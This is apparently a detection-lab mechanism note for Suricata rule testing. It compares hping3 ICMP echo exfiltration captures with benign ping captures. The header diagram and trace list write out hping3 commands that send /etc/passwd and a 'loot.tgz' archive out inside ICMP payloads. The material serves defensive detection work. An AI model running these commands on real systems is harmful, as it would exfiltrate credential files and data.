# Mechanism: hping3 -1 -E <file> -d <size> ICMP echo exfiltration vs normal pings

**Who is who:** the attacker (or client) is the lab's `generator` service; the victim (or server) is the `victim` service. Docker gives them new addresses on every run: each trace's document opens with them.

```mermaid
sequenceDiagram
  participant G as generator
  participant V as victim
  G->>V: attack-text.pcap, hping3 -1 -E /etc/passwd -d 100 -c 15, attack-binary.pcap, hping3 -1 -E loot.tgz -d 1000 -c 15
  V-->>G: server replies
```

Attack traces: attack-text.pcap: hping3 -1 -E /etc/passwd -d 100 -c 15; attack-binary.pcap: hping3 -1 -E loot.tgz -d 1000 -c 15.
Benign traces: benign.pcap: iputils ping (56 and 1000 bytes, -p ff) and busybox ping (56, 500 bytes).
What a detector keys on: see the rule header comments in rules-suricata/ (Signal line).

## attack-text.pcap

```mermaid
sequenceDiagram
  participant G as generator
  participant V as victim
  G->>V: attack-text traffic
```

Real lab capture of mode attack-text; the rule must fire.

## attack-binary.pcap

```mermaid
sequenceDiagram
  participant G as generator
  participant V as victim
  G->>V: attack-binary traffic
```

Real lab capture of mode attack-binary; the rule must fire.

## benign.pcap

```mermaid
sequenceDiagram
  participant G as generator
  participant V as victim
  G->>V: benign traffic
```

Real lab capture of mode benign; must stay silent (look-alike traces are reported only).

## References
- [MITRE ATT&CK](https://attack.mitre.org/) — T1048.003 Exfiltration Over Unencrypted Non-C2 Protocol (attack.mitre.org/techniques/T1048/003/)
